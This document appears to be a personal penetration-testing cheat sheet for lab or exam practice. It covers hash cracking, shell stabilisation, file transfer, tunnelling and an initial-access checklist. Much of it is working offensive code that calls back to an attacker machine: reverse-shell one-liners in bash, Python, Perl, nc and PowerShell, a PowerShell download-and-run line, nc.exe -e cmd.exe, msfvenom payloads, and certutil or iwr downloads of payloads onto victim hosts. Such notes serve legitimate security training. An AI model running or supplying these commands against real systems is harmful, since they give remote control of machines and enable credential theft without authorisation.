==🔵You will not be knowing all avenues before hand; that's why you are building up your methodology
**You don't need to know how to exploit every possible vulnerability. You need to know how to approach something you haven't seen before.**
That's what penetration testing actually tests.==
# ==🟣Common :==
## ==🔵Troubleshooting :==

MTU/packet fragmentation
Issue : 
If terminals get stuck 
If RDP screen is black 
If websites are not loading 

Reconnect to VPN

Lower MTU:
If connected to vpn : 
```
sudo ip link set dev tun0 mtu 1400
sudo ip link set dev tun0 mtu 1000
```
If updating own kali and browsing : 
```
sudo ip link set dev eth0 mtu 1000
```
Also, ensure that you are using Google's DNS servers in your Kali by running these commands:  
```
sudo chattr -i /etc/resolv.conf

sudo bash -c "" echo nameserver 8.8.8.8 > /etc/resolv.conf"" && sudo bash -c "" echo nameserver 8.8.4.4 >> /etc/resolv.conf""
```

## ==🔵SSH into a user==

General syntax :
```
ssh username@ip
```

To SSH into a user using a private key:
```
ssh -i <private_key> <username>@<target_ip>
```

If error :
```
ssh -o HostKeyAlgorithms=+ssh-rsa patrick@192.168.241.39
```

## ==🔵To connect to RDP : ==

BLACK SCREEN : lower mtu to 1000
```
xfreerdp /v:<Windows_IP> /u:<USERNAME> /p:<PASSWORD> /cert:ignore /dynamic-resolution
```
or
When it isn't connecting : 
```
xfreerdp /v:<Windows_IP> /u:<USERNAME> /p:<PASSWORD> /cert:ignore /dynamic-resolution /sec:rdp
```
or 
```
xfreerdp /v:10.48.143.132 /u:user /cert:ignore /sec:rdp /size:1280x720 /smart-sizing
```
Enter the password when prompted.


## ==🔵Hash cracking : ==

Whenever you find a hash, first try [https://crackstation.net/](https://crackstation.net/)
If that doesn't work, try John the Ripper or Hashcat. Let it run for not more than 10 minutes.

Google it first, use hashes.org,
then try `rockyou.txt` wordlist with both hashcat and john. Because sometimes one tool cracks but the other doesn’t. So always try both. Max time I would before moving on is like 15 min. If it still doesn’t crack it’s highly likely that it’s not the intended way.

----

==🔵UNZIP THE rockyou.txt.gz file first==
```
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

----

john will automatically identify the hashing algorithm
```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
Then show the recovered password:
```
john --show hash.txt
```

-----------

TO GET THE HASH FIRST FROM SYSTEM AND SAM : 
```
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -sam sam -system system LOCAL
```

----

AFTER YOU GET THE HASH FROM SAM AND SYSTEM : 

Online :
NTLM hash to password : 
https://ntlm.pw/
use NT option

Offline : 
For Password Hashes from ==🔴SAM and SYSTEM== files : 
```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt --format=nt
```
Original format of Hash `Username : RID : LM hash : NT hash`
In the `hash.txt` file you have to put only the `NT Hash` part
Then show the recovered password:
```
john --show --format=nt hash.txt
```

==🔴OR YOU CAN EVEN PASS THE HASH FROM HERE IF ITS AD==

----

For common ==🔵Kerberoasting== hashes (`$krb5tgs$...`), John the Ripper can use:
```
john --format=krb5tgs hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```
==🔵or you can use `--format=krb5asrep` as per requirement of hash==
Then show the recovered password:
```
john --show --format=krb5tgs hash.txt
```

---------

For ==🔵NetNTLMv2== hash
Save the complete NetNTLMv2 line from Responder into a file:
```
nano hash.txt
```
The line typically follows this format:
```
USERNAME::DOMAIN:SERVER_CHALLENGE:NT_PROOF_STR:RESPONSE
```
Keep the entire captured line intact.
Crack it with John
```
john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

## ==🔵Password cracking : ==

#### ==🔴.zip files==

```
zip2john winrm_backup.zip > ziphash
```

```
john ziphash --wordlist=/usr/share/wordlists/rockyou.txt
```

open the zip and search for any passwords/secrets
read all files in the zip

then check for password reuse as well
```
sudo su
or 
su root
```

----

Try normal extraction
```
unzip backup.zip
```
The extraction fails because of the encrypted archive format.

Use 7-Zip
```
7z e backup.zip
```
The command prompts for a password.

then again repeat from starting (crack hash)

#### ==🔴.pfx files==

It's a certificate file which you can use for authentication 
A PFX file is a PKCS#12 container that can hold a certificate and its associated private key.

Generate the PFX hash:
```
pfx2john legacyy_dev_auth.pfx > legacyy_dev_auth.hash
```
Run John:
```
john --wordlist=/usr/share/wordlists/rockyou.txt legacyy_dev_auth.hash
```

Extract the client certificate:
```
openssl pkcs12 -legacy \
  -in legacyy_dev_auth.pfx \
  -clcerts -nokeys \
  -out cert.pem
```

Extract the private key:
```
openssl pkcs12 -legacy \
  -in legacyy_dev_auth.pfx \
  -nocerts -noenc \
  -out key.pem
```
Enter `password` when prompted.

Verify the certificate subject:
```
openssl x509 -in cert.pem -noout -subject
```
It will give output as : 
```
subject=CN=<ACCOUNT NAME>
```
The certificate identifies the account username.
Why this matters: WinRM supports certificate-based authentication. You now have the certificate and private key needed to attempt authentication without using a conventional account password.

#### ==🔴.kdbx files (Keepas)==

Generate the hash:
```
keepass2john Database.kdbx > kp.hash
```

Crack the master password
```
john --wordlist=/usr/share/wordlists/rockyou.txt kp.hash
```

Check the recovered password:
```
john --show kp.hash
```
KeePass password recovered

Open the database
Install KeePassXC if required:
```
sudo apt install keepassxc-full -y
```
Open the vault:
```
keepassxc Database.kdbx
```
Enter:
```
<recovered password>
```
Inside the database, inspect the entries.

#### ==🔴.xlsx==

We now have:
```
DA-Recovery.xlsx
```
This workbook is password-protected.

Extract the Office hash
On Kali:
```
office2john DA-Recovery.xlsx > off.hash
```

Crack the password
```
john --wordlist=/usr/share/wordlists/rockyou.txt off.hash
```

Check the result:
```
john --show off.hash
```

Workbook password recovered
```
Password: P@ssw0rd
```

Open the workbook
Open the file using LibreOffice Calc:
```
libreoffice DA-Recovery.xlsx
```

Enter:
```
P@ssw0rd
```

The workbook initially displays a sheet named:
```
Employee Directory
```
This is a decoy sheet.

Reveal the hidden sheet
In LibreOffice:
```
Sheet → Show Sheet
```
Select the hidden sheet.
The hidden sheet contains:
```
Username: abc
Password: abc
```
Confirm that `<user>` is a member of the **Domain Admins** group.
#### ==🔴.pdf==

Extract a hash that that John can work with:
```
pdf2john Infrastructure.pdf > pdf.hash
```

John :
```
john --wordlist=/usr/share/wordlists/rockyou.txt --rules=best64 pdf.hash
```

Open the pdf :
```
evince Infrastructure.pdf
```

## ==🔵If you find any encoded string : ==

Use cyberchef magic to decode it
## ==🔵Stabilize Shell : ==

enter one by one :
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

==🔵If python3 isn't available, try:==
```
python -c 'import pty; pty.spawn("/bin/bash")'
```

------

==🔴IF PYTHON ISN'T AVAILABLE ON THE TARGET MACHINE (USING SOCAT) :==

On the attacker machine, we started a listener:
```
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

On the target machine, we executed the following command:
```
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:192.168.45.232:4444
```
This established a fully interactive TTY session, with options ensuring proper terminal behavior.
Don't need to stabilize shell here now

---------

==🔴IF PYTHON ISN'T AVAILABLE ON THE TARGET MACHINE (USING PERL) :==

We start a _Netcat_ listener on port 4444 `nc -nvlp 4444` and use the webshell to send a reverse shell to our Kali IP

we find success with a _perl_ 1-liner reverse shell
change kali ip here
```
perl -e 'use Socket;$i="192.168.49.91";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

We spawn a tty shell with
```
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm-256color
```

## ==🔵File Transfer==

```
cat <filename> | grep -i "<word>" -C 10
#10 lines before and 10 lines after
```
### ==🔵If file not downloading : ==

The error `Access to the path 'C:\nc.exe' is denied` occurs because you're trying to save `nc.exe` directly in `C:\`, and your current user does not have permission to write there.

check for your writeable permissions in current folder : 
```
icacls .
```
switch folders until you get look for  W (Write-only access)* , M (Modify access), F (Full access)

switch to these folders and try : 
```
cd C:\Users\Public
cd C:\Windows\Tasks
cd C:\Temp
```

----

### ==🔴Linux → Windows (wget)==

on kali :
```
python3 -m http.server 80
```

on windows :
```
wget <kali ip>/<file name> -o <file name>
OR
wget -usebasicparsing <kali ip>/PowerUp.ps1 -o PowerUp.ps1
```
### ==🔴Linux  → Linux (curl/wget)==

FIRST SWITCH TO :
```
cd /tmp
```
on attacker :
```
python3 -m http.server 80
```
download on other linux :
```
curl http://<ip>:80/filename -o filename
curl http://192.168.45.193:80/reverse.exe -o reverse.exe
or
wget http://<ip>:80/filename
```

### ==🔴Linux  → Linux (scp)==

On kali (attacker machine) :
```
scp <victim username>@<victim ip>:<full path to file> .
# example path : /opt/backup/sitebackup3.zip
```

### ==🟢Transfer `nc.exe` to windows : ==

Transfer `nc.exe` to windows and get a reverse shell : 
Download 64 bit netcat : 
```
https://github.com/int0x33/nc.exe/blob/master/nc64.exe
```
if required then download 32 bit x86 netcat
```
https://github.com/int0x33/nc.exe/
```
start python server : 
```
python3 -m http.server 8000
```
download on windows :
```
powershell iwr http://<kali ip>:8000/nc.exe -o nc.exe
```
to get shell back from windows to kali : 
start a listener on Kali:
```
rlwrap -f . nc -lvnp 4444
```
windows command to get reverse shell of cmd : 
```
nc.exe -e cmd.exe <kali ip> 4444
```

### ==🟢Kali Linux → Windows== 

Start server on kali : 
```
python3 -m http.server 8000
```
you won't be able to start on 80 on victim machine if it already has something running (for Linux victims)

Windows get file : 
```
cd C:\Users\Temp

certutil -f -urlcache http://<kali ip>:8000/<which file to download> "<downloaded file name/path>"

or 
certutil.exe -urlcache -split -f http://10.150.72.11:8000/shell.exe shell.exe
```
`certutil` by default uses port 80 , if python server is on another port , you have to mention it in the `certutil` command

PowerShell : 
```
powershell iwr http://KALI_IP:8000/filename -o filename

powershell -Command "iwr 'http://<kali ip>:8000/reverse.exe' -OutFile 'C:\Program Files\File Permissions Service\filepermservice.exe'"
```

==🔵If you want to download directly to a path :==
==🔵KEEP NAME OF .EXE SAME AS THAT OF `service name.exe`==
```
certutil -f -urlcache http://<kali ip>:8000/<which file to download> "<downloaded file name/path>"
```

==🔵or if you want in current directory : ==
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe reverse.exe
```
==🔵then transfer to desire directory : ==
```
move <file name from current folder> <full path with with file name>
```

### ==🟢Windows → Kali Linux using SMB==
On Kali start SMB server : 
```
impacket-smbserver share . 
# if error : "Your system requires SMB2 or higher" : 
impacket-smbserver share . -smb2support
```
On windows transfer files : 
```
copy <input file name> \\<kali ip>\share\<output file name>
# ex. copy windows.txt \\192.168.131.128\share\windows.txt
```

### ==🟢Windows (AD) → Kali (SCP)==

Kali:
```bash
sudo systemctl start ssh
```

Windows PowerShell:
```
powershell
```

For a file : 
```powershell
scp C:\path\to\file.txt kali@<KALI_IP>:/home/kali/Downloads
```

For a directory :
```
scp -r "C:\temp\Active Directory" kali@<KALI_IP>:/home/kali/Downloads/
```
1. Spaces in the folder name: `Active Directory` must be enclosed in quotes.
2. Copying a directory: use `-r` to copy a directory recursively.
### ==🟢Windows (AD - authenticated SMB share) → Kali Linux==

#### On Kali

Create a folder:

```
mkdir -p ~/bloodhound-share
```

Start the SMB server:

```
sudo impacket-smbserver share ~/bloodhound-share -smb2support -username labuser -password LabPassword123
```

Leave that terminal running.

#### On the Windows AD machine

Connect to it:

```
net use \\10.150.71.44\share /user:labuser LabPassword123
```

Then copy:

```
copy 20261008121652_BloodHound.zip \\10.150.71.44\share\
```

### ==🟢Netcat (to get shell back on kali and not use windows rdp): ==

Download 64 bit netcat : 
if required then download 32 bit x86 netcat
```
https://github.com/int0x33/nc.exe/
```
RDP into target
```bash
xfreerdp /v:10.49.147.79 /u:user /p:password321 /cert:ignore /dynamic-resolution
```
start python server
```bash
python3 -m http.server 8000
```
on windows , get file from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/nc64.exe -o nc64.exe
```
start listener on kali : 
```bash
rlwrap -f . nc -lvnp 4444
```
on windows execute rev shell : 
```cmd
nc64.exe -e cmd.exe 192.168.163.199 4444
```

-----
### ==🟢If the victim linux doesn't have wget , curl , nc , ping: ==

we'll use python to transport it

on attacker start server : 
```
python3 -m http.server 80
```

make a script : `gedit test.py`
edit the `kali ip` , `file name` and the `output file name` also here
```
import urllib.request

url = 'http://<KALI IP>/<FILE NAME>'
output_file = '<OUTPUT FILE NAME>'

try:
    with urllib.request.urlopen(url) as response, open(output_file, 'wb') as out_file:
        out_file.write(response.read())
    print(f"Downloaded {url} to {output_file}")
except Exception as e:
    print(f"Failed to download {url}: {e}")
```

base64 encode the file and make it to a file called `s`
```
cat test.py | base64 > d
```

now see the contents of the new file with the base64 encoded value : 
```
gedit d
```
copy the whole value

now in the linux reverse shell you have already of the victim : 
paste the base 64 output you got 
```
echo "the base64 value" | base64 -d > test.py
```
we decode the base64 there and then redirect it to `test.py`

then run it 
```
python3 test.py
```


## ==🔵Reverse Shells : ==

==🔵Listener : ==
```
rlwrap -cAr nc -lvnp 4444
```

==🔴Priority order :==

==🔵1. Bash -i : ==
```
sh -i >& /dev/tcp/192.168.142.71/4444 0>&1
```
==🔵2.Python3 #1==
```
export RHOST="192.168.142.71";export RPORT=4444;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("sh")'
```
==🔵3.nc mkfifo :==
```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.142.71 4444 >/tmp/f
```


==🔴if we didn't wanted a call back to our listener using a reverse shell<br>we could have gotten system in same shell as well==
```
PrintSpoofer64.exe -c "C:\Windows\System32\cmd.exe" -i
```

go to > https://www.revshells.com/ > msfvenom > Windows Stageless Reverse TCP (x64)

==🔵For 64 bit windows : ==
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali IP> LPORT=4444 -f exe -o reverse.exe
```
==🔵For 32 bit x86 architecture : ==
```
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.138 LPORT=4444 -f exe -o reverse.exe
```

==🔴Listener : ==
```
rlwrap nc -lvnp 4444
```

#### ==🔵PowerShell : ==
Exploit Script : 
replace the kali ip here 
Use single quotes for the outer PowerShell string and keep the inner command in double quotes:
```
$cmd = 'powershell -c "IEX(New-Object System.Net.WebClient).DownloadString(''http://192.168.163.199:8000/mypowershell.ps1'')"'
```

with your reverse shell looking like:
Payload script : 
replace the kali ip here 
```
$client = New-Object System.Net.Sockets.TCPClient("192.168.163.199",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```
you should get a shell on your Netcat listener on port 4444

#### ==🔵Reverse shell in Metasploit Multi Handler : ==

Both the reverse shell you are creating and the payload you are setting in multi handler should be same value
create reverse shell For Metasploit Meterpreter handler : 
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.138 LPORT=4444 -f exe -o reverse.exe
```
transfer to windows 
now back on kali start listener 
```
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST <SET LHOST>; set LPORT 4445;exploit"
```
now run our reverse shell on windows : 
```
reverse.exe
```
## ==🔵Port Forwarding/Pivoting ==

### ==🟢How to find if we need pivoting 1==

Enumerate the host's networking — it is **dual-homed**:
```bash
adminuser@mail:~$ ifconfig
eth0: inet 10.10.155.5   netmask 255.255.255.0    # external
eth1: inet 10.10.10.5    netmask 255.255.255.0    # INTERNAL
```
`eth0` and `eth1` both are present

Open a dynamic SOCKS proxy over SSH:
keep this open in a new terminal and leave it there
```bash
ssh adminuser@10.10.155.5 -i id_rsa -D 1080
```

Point proxychains at the SOCKS proxy:
```bash
sudo gedit /etc/proxychains4.conf
# last line add:
socks5 127.0.0.1 1080
```

Because `ping`/ICMP is awkward through SOCKS, run a host-discovery sweep **on the pivot host itself**:
```bash
# ping.sh (run on MAIL)
#!/bin/bash
SUBNET="10.10.10"
for i in $(seq 1 254); do
  IP="$SUBNET.$i"
  ping -c 1 -W 1 "$IP" > /dev/null && echo "$IP is up"
done
```

```bash
adminuser@mail:~$ ./ping.sh
10.10.10.1 is up        # exclude gateway
10.10.10.5 is up        # the pivot itself
10.10.10.15 is up
10.10.10.25 is up
10.10.10.35 is up
10.10.10.225 is up
```

Record the in-scope internal targets on Kali:
```bash
# targets.txt
10.10.10.15
10.10.10.25
10.10.10.35
10.10.10.225
```

then for any command , use : 
```
proxychains <command as it is>
```

### ==🟢How to find if we need pivoting 2==


For pivoting sets : 
login and check : 
```
ipconfig
```
You will find 2 interfaces : 
```
Ethernet adapter Ethernet:

IPv4 Address         10.0.2.7
Subnet Mask          255.255.255.0
Default Gateway      10.0.2.1

----------------------------------

Ethernet adapter Ethernet 2:

IPv4 Address        10.0.0.8
Subnet Mask         255.255.255.0
Default Gateway     10.0.0.138
```

OR 

```
Get-NetIPAddress | Select-Object InterfaceAlias,IPAddress,PrefixLength
```
output : 
```
InterfaceAlias               IPAddress                              PrefixLength
--------------               ---------                             ------------
Ethernet 2                    10.0.0.8                                       24
Ethernet                      10.0.2.7                                       24
```
From the `PrefixLength` we get the subnet also , 
so from here we get : 
so it will become : (make the last digit 0 if its /24)
```
10.0.0.0/24    #this is our external network range which we are able to reach
and
10.0.2.0/24    #this is the internal network range which we have to port forward to
```

### ==🔴Using Nmap Scan the subnet first==

after gaining initial access , to ==🔵discover more devices on same network== use nmap to scan
download from : (on kali attacker machine)
```
https://github.com/andrew-d/static-binaries/blob/master/binaries/linux/x86_64/nmap
```
transfer to victim machine

see the current subnet 
```
ip route
route
```
this will tell you the internal subnet you have to scan to know what all hosts are present

then run :
```
chmod +x nmap
./nmap -v -sn <victim ip>/24   # /24 since only last octet is changing in subnet
```
remove first (gateway) and last ip (broadcast) from the result
and also remove your current machine ip from which you are running `nmap` from

now from the list of ips you found , now properly scan then again with nmap
```
./nmap IP1 IP2 -v -Pn -T5
```

now check which machine you can access now 
```
./nmap -p0-100 -vv <different left ips>
```

### ==🟢Ligolo-NG==

TUNNEL ALL YOUR TRAFFIC THROUGH THIS MACHINE

Ligolo-ng creates a virtual network interface (TUN) on your attacking machine.
You add routes to internal subnets, allowing applications to communicate through the tunnel without individually configuring SOCKS support.
1. You don't have to prepend every single command with `proxychains`
2. don't need to set up foxy proxy for websites and then remove it for google search
3. it is faster than proxy chains

----

Download from : 
https://github.com/nicocha30/ligolo-ng/releases

Agent on victim windows/linux
proxy on attacker kali

==🔵For windows victim :==
download : 
```
ligolo-ng_agent_0.9.2_windows_amd64.zip
```
unzip it 
transfer the `agent.exe` to the windows victim

==🔵For Linux victim : ==
```
ligolo-ng_agent_0.9.2_linux_amd64.tar.gz
```

==🔵For attacker kali download the proxy : : ==
Download `ligolo-ng_proxy_0.9.2_linux_amd64.tar.gz`
```
tar -xvzf ligolo-ng_proxy_0.9.2_linux_amd64.tar.gz
```

To unzip : 
```
tar -xvzf ligolo-ng_proxy_0.9.2_linux_amd64.tar.gz

tar -xvzf ligolo-ng_agent_0.9.2_linux_amd64.tar.gz
```

Transfer the agent to the victim Linux machine :
```
python3 -m http.server 80
curl <KALI IP>/agent -o agent #or wget for windows victim
chmod +x agent #if kali victim
```

On kali/attacker machine :
```
sudo ./proxy -selfcert
```
Enable Ligolo-ng WebUI? No
Allow CORS Access from https://webui.ligolo.ng? No

On victim :
```
./agent -connect <KALI IP>:11601 -ignore-cert
```


Go back to the terminal running Ligolo-ng proxy.

on kali ligolo session : 
```
session
```
it will ask to specify the session 
ex. enter `1` 

Then enter (in victim windows):
```
ifconfig
```
There will be 
```
Interface 0 ---- Ethernet
Interface 1 ---- Ethernet2
```
see which you were not able to reach 
In 
for ex. `10.0.2.7/24` will become `10.0.2.0/24`

At the Ligolo prompt, add new interface : execute:
```
interface_create --name ligolo
#we created a new interface names "ligolo"
```
check : 
```
iflist
```


now we want to add route : 
```
add_route --name ligolo --route 10.0.2.0/24
# we add a new subnet to our "ligolo" interface
```
check : 
```
iflist
```

Now activate the tunnel:
```
start
```
Your Ligolo tunnel should now be active.

now you can do 
```
netexec smb 10.0.2.0/24
```


-----

OLDER : 

Before adding a route, go back to your compromised target shell and execute:
Ways to find routes to add :
```
ip a
cat /proc/net/fib_trie
cat /proc/net/dev
cat /proc/net/arp
```
You should find a route similar to:
```
172.17.0.0/16 dev docker0
```
Add the Route Through Ligolo
Back in the Ligolo proxy terminal, execute:
```
interface_add_route --name ligolo --route 172.17.0.0/16
```

NOTE : IF YOUR KALI ALREADY HAS A `docker0:172.17.0.0/16` interface , it will overlap with the ligolo tunnel so use `another route subnet/specific ip and subnet` in ligolo
Add a /32 route : Route only Jenkins through Ligolo:
```
interface_add_route --name ligolo --route 172.17.0.2/32
```

| Route           | What it covers              |
| --------------- | --------------------------- |
| `172.17.0.2/32` | Only Jenkins                |
| `172.17.0.0/24` | 172.17.0.1 – 172.17.0.254   |
| `172.17.0.0/16` | 172.17.0.1 – 172.17.255.254 |

Now activate the tunnel:
```
start
```
Your Ligolo tunnel should now be active.
to stop the tunnel : 
```
stop
```

NOW YOU CAN RUN ANY COMMAND FROM KALI

to see the running routes :
```
iflist
```
to add a new route :
```
interface_add_route --name ligolo --route 172.28.96.0/20
```
to see the help you can enter in the ligolo terminal :
```
help
```

#### Other : 
##### Normal Usage

1. On your attacker machine, start by creating a **TUN interface** named `ligolo` .

   ```bash
   sudo ip tuntap add user <user_here> mode tun ligolo
   sudo ip link set ligolo up
   ```
2. Run the LIGOLO-NG proxy server on the attacker machine:

   ```bash
   sudo ./proxy -selfcert
   ```
3. Move the LIGOLO-NG agent to the pivot host and run it:

   ```bash
   # Windows
   .\win-agent.exe -connect 192.168.243.12:11601 -ignore-cert

   # Linux
   ./agent -connect 192.168.243.12:11601 -ignore-cert
   ```
4. We should get a **Connection established** in the attacker's machine which confirms that the agent was successfully connected to our proxy server. Next, select the session so Ligolo knows which agent we’re working with:

   ```bash
   session
   <SELECT THE ID of the session>
   ```
5. In the victim machine, find the internal interface and add it to the ligolo route in a new terminal window:

   ```bash
   sudo ip route add 10.10.3.0/24 dev ligolo
   ip route list # Verify if added
   # You can also use the autoroute command in the proxy session to add it automatically 
   ```
6. Return to the Ligolo proxy session and initial the tunneling process by entering the `start` command.
7. Verify if you can access the internal network:

   ```bash
   nmap --unprivileged 10.10.3.0/24
   netexec smb 10.10.3.0/24
   ```

##### How to get files from the Attacker

1. Go to the ligolo proxy session and set up the listener and redirect connections to a desired address.

   ```bash
   listener_add --addr 0.0.0.0:8888 --to 127.0.0.1:80 # Redirect Pivot IP:8888 to Kali:80
   listener_list # To check if added
   ```
2. To verify, we can try a file transfer.

   ```bash
   # Set up a python web server on Kali port 80
   python3 -m http.server 80

   # On a internal host, access port 8888 of the pivot
   certutil.exe -f -urlcache http://PIVOT_IP:8000/file.txt file1
   ```

##### How to get a Reverse Shell back to the Attacker

1. Go to the ligolo proxy session and set up the listener and redirect connections to a desired address.

   ```bash
   listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:443 # Redirect Pivot IP:4444 to Kali:443
   listener_list # To check if added
   ```
2. To verify, we can try a reverse shell.

   ```
   # Create a reverse shell payload
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=<PIVOT_IP> LPORT=4444 -f exe -o rev.exe

   # Set up a reverse shell listener on Kali port 443
   penelope -p 443

   # On a internal host, get rev.exe and run it
   .\rev.exe
   ```

### ==🟢SSH :== 

to do local port forwarding :
```
ssh -L <attacker local port>:<target ip>:<target port> root@<through which ip> -i id_rsa -fN 

localhost:8000      # now everything visible on this 
127.0.0.1:8000
```
to do remote port forwarding :
```
ssh -R <local port to open>:<which final internal network machine ip>:<which target port to forward to of internal network machine> kali@<kali ip> -fN
```
to do dynamic port forwarding : (on kali)
```
ssh -D 9050 -i id_rsa root@<ip to forward traffic to>
```



### ==🟢Chisel with SOCKS (for dynamic port forwarding) :==

==🔵Download chisel from : ==
```
https://github.com/jpillora/chisel/releases/tag/v1.12.0
```

==🔵For attacker kali server : ==
Download `chisel_1.12.0_linux_amd64.gz` 
```
gunzip chisel_1.12.0_windows_amd64.zip 
chmod +x chisel_1.12.0_linux_amd64.gz      #make it executable
mv chisel_1.12.0_linux_amd64.gz chisel     #rename it for convenience
sudo apt install chisel     #kali linux - attacker 
```

edit : 
```
gedit /etc/proxychains4.conf 
```
add in last : 
```
sudo gedit /etc/proxychains.conf
add line in last : socks5 127.0.0.1 9050
```
remove the socks4 line if present in last (comment it out by adding `#` in start)

on kali (attacker machine) : 
```
./chisel server -p 8000 --socks5 --reverse
OR
chisel server -p 8000 --socks5 --reverse
```
leave it running , open another terminal

==🔵For windows victim : ==
now we want the windows version of it : `chisel_1.12.0_windows_amd64.zip `
```
unzip chisel_1.12.0_windows_amd64.zip 
```
now transfer the windows tools over to the windows machine `chisel.exe`
start a python server and transfer over

```
chisel.exe client <KALI_IP>:<kali listening port of server> R:socks
#.\chisel.exe client 10.10.10.5:8000 R:socks

# If you needed some other port for socks
#chisel.exe client <KALI_IP>:8000 R:<SOCKS_PORT>:socks
```
leave it running , open another terminal

==🔵For Linux victim : ====
```
https://github.com/jpillora/chisel/releases
```
Download `chisel_1.13.0_linux_amd64.gz` then `gunzip`
Then if you have a linux victim , tranfer it to there , then give permissions
```
chmod +x
#on the victim linux
./chisel client <KALI_IP>:8000 R:socks
```
then you can do `crtl+c` now on victim so you can run any commands on the victim as well side by side, the chisel conenction will still be there

-----

#### ==🟢USAGE : ==

==🔴FOR EVERY COMMAND YOU WANT TO RUN NOW , JUST USE THIS BEFORE THE COMMAND :==
```
proxychains -q <COMMAND>
```

==🔵Now curl the website :==
```
proxychains -q curl 10.200.85.150
```

==🔵To run nmap now ==
YOU HAVE TO USE THE `-sT` PARAMETER
```
proxychains -q nmap -sT 172.16.1.128 -p 21,22,23,80 -Pn -v
```

==🔵To do it in browser : ==
In foxy proxy browser extension : 
add new proxy :
```
Title : socks
Type : SOCKS5
Hostname : 127.0.0.1
Port : 1080
```
then turn on the proxy and go to the url

==🔴IF YOU WANT TO USE OTHER TABS OR SERACH SOMETHING ON GOOGLE 
YOU HAVE TO FIRST TURN OFF YOUR PROXY==

==🔵TO RUN AN EXPLOIT : ==

```
proxychains -q python3 exploit.py
```

### ==🟢Chisel :== 

On kali :
```
sudo apt install chisel     #kali linux - attacker 
```

Linux victim : 
```
https://github.com/jpillora/chisel/releases
```
Download `chisel_1.13.0_linux_amd64.gz` then `gunzip`
Then if you have a linux victim , tranfer it to there , then give permissions
```
chmod +x
#on the victim linux
```

Windows victim :
```
https://github.com/jpillora/chisel/releases  # windows 
chisel_1.12.0_windows_amd64.zip
```


Attacker / Kali — start server : 
```
chisel server -p 8080 --reverse
```
Pivot / Win1 — connect back to Kali and create reverse forward : 
```
chisel.exe client <KALI_IP>:<CHISEL_PORT> R:<LOCAL_PORT>:<TARGET_IP>:<TARGET_PORT>
```


# ==🟣Initial Access ==

==🔴FOR ANY NAME YOU FIND search it up on google also ==
```
name <version> exploit (poc/github)
<name> exploit poc github
searchsploit <any name you get>
cve 2007-4560 poc (github also)
```

```
pip install -r requirements.txt --break-system-packages
```

#### ==🔴Methodology : ==

Remember for windows use `base64-encoded PowerShell reverse shell` and not linux reverse shells we don't know if the target has windows running (usually if it has IIS running) or linux so try both

1. [ ] run nmap scan on TCP
2. [ ] run nmap scan on UDP , check if SNMP is open
3. [ ] visit website on the all ports running http , don't go by the port number only
4. [ ] which offsec pg machine has "website name or open ports name"
5. [ ] Directory brute force the website
6. [ ] Check the webiste name or any name or version name on searchsploit
7. [ ] When you find a service, dont just look for CVEs. Google the service and find all the ways to exploit it
8. [ ] in nmap port scan if any new service with new name , search it up on searchsploit
9. [ ] after you upload a reverse shell 
- [ ] you have to browse also to the file location `http://192.168.142.16/shell.php`
- [ ] or find the folder where it is getting uploaded 
- [ ] or if you uploaded a web shell : `http://192.168.142.16/shell.php?cmd=id`
1. [ ] on google , `name <version> exploit (add : poc github)`
2. [ ] visit the webistes with `https://` also , even though it says `http://`
3. [ ] from the `nmap` results that additional HTTP servers were running **Apache**. 
upload PHP reverse shell to `C:/xampp/htdocs` ; then browse the website on all ports running http (apache) then call back
4. [ ] Browse to a non-existent path on the website to check if it gives version number
5. [ ] for all services running , check their version number and search for their exploit
6. [ ] `<url>`/.git
7. [ ] `.ssh` keys , check in `C:\Users\<username>\.ssh\id_rsa`
8. [ ] Check if virtual hosting is present (add to /etc/hos)
9. [ ] Check: `/CHANGELOG(can give versions), /robots.txt, /sitemap.xml, /sitemap, /.git/, /.env, /web.config, /backup.zip, /<hostname>.zip`
10. [ ] if there's a lfi , search where the configuration files of the service is , then read it using the lfi
11. [ ] search for `<service name>/<website name>` exploit on google , read the exploit to check if we have to change the ip and port and start up a listener
12. [ ] use wappalyzer
13. [ ] do wordpress scan on the website
14. [ ] to run python exploit try both `python2 abc.py` and `python3 abc.py`
15. [ ] use last resort of msfconsole , it the exploit requires heavy modification , do rest 2 machines first then
16. [ ] check exploit for version of smb
17. [ ] Check default credentials. Find a username without a password? Guess the username as a password. Did you check publicly exposed documents for usernames?
18. [ ] Also, password reuse is absolutely a thing. Find a new username or password? Respray, especially with netexec (nxc) on Windows. And remember, spray usernames as passwords.
19. [ ] visit all ports on the ip with http running  and directory brute force all those ports
